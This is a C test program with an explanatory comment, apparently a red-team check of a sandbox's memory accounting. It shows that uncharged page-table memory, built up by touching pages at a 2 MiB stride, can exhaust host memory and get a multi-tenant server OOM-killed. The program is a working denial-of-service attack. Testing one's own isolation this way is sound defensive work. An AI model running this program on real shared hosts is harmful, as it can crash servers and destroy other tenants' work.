// Attack 1 on faults' account (arch-faults purse.rs/layout.rs): confined-process PAGE TABLES are host
// memory the purse never charges. layout.rs `pages_used()` = mem_used + (fs memory+bytes)/4096 - before:
// guest program pages and file pages ONLY. A guest that touches one page per wide stride forces one fresh
// last-level page-table page (4 KiB) per touched page -- and a PMD/PUD page per larger stride -- so the
// host's PTE memory balloons while the COUNTED mem_used stays tiny. The account keeps granting (it sees
// room); the host does not. If it tips the host over, the OOM killer takes the WHOLE server -> every
// tenant dies (rule 5 -> rule 1 blast radius), which the faults session flags as its own "largest risk".
//
// Run as one job under `pk jobs ROOT N` (the 0004 tool prints `pte` and `free+ host-`): watch `pte` climb
// while `anon` (the counted pages) stays low, and whether a neighbour job survives / the server is OOM-killed.
// CONTROL: argv stride = 4096 (contiguous) touches the same number of pages in one PT per 512 -> `pte`
// stays ~0.2% of resident and the server survives. The bite is pte >> anon with a wide stride.
//
// args: tablebomb N STRIDE_BYTES  (default 200000 pages, 2 MiB stride = 1 last-level PT per touched page)
#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <sys/mman.h>
#include <unistd.h>
int main(int argc, char **argv){
  long n = argc > 1 ? atol(argv[1]) : 200000;
  long stride = argc > 2 ? atol(argv[2]) : (2L<<20);
  size_t span = (size_t)n * stride;
  char *base = mmap(0, span, PROT_READ|PROT_WRITE, MAP_PRIVATE|MAP_ANONYMOUS|MAP_NORESERVE, -1, 0);
  if (base == MAP_FAILED){ perror("mmap"); return 2; }
  long touched = 0;
  for (long i = 0; i < n; i++){ base[(size_t)i*stride] = 1; touched++;
    if ((i & 16383) == 0){ fprintf(stderr, "touched %ld / %ld (resident ~%ld MiB)\n", touched, n, touched*4/1024); } }
  printf("tablebomb: %ld touched pages over %zu MiB span, stride %ld; counted mem ~%ld MiB, host last-level PTs ~%ld MiB\n",
         touched, span>>20, stride, touched*4/1024, (stride>=(2L<<20)) ? touched*4/1024 : touched*4/1024/(stride/4096));
  fflush(stdout);
  // Hold at the peak so the harness can read the pte/host columns and see whether the account over-grants.
  for (long s = 0; s < 180; s++){ for (long i = 0; i < n; i += 1024) base[(size_t)i*stride] ^= 2; sleep(1); }
  return 0;
}
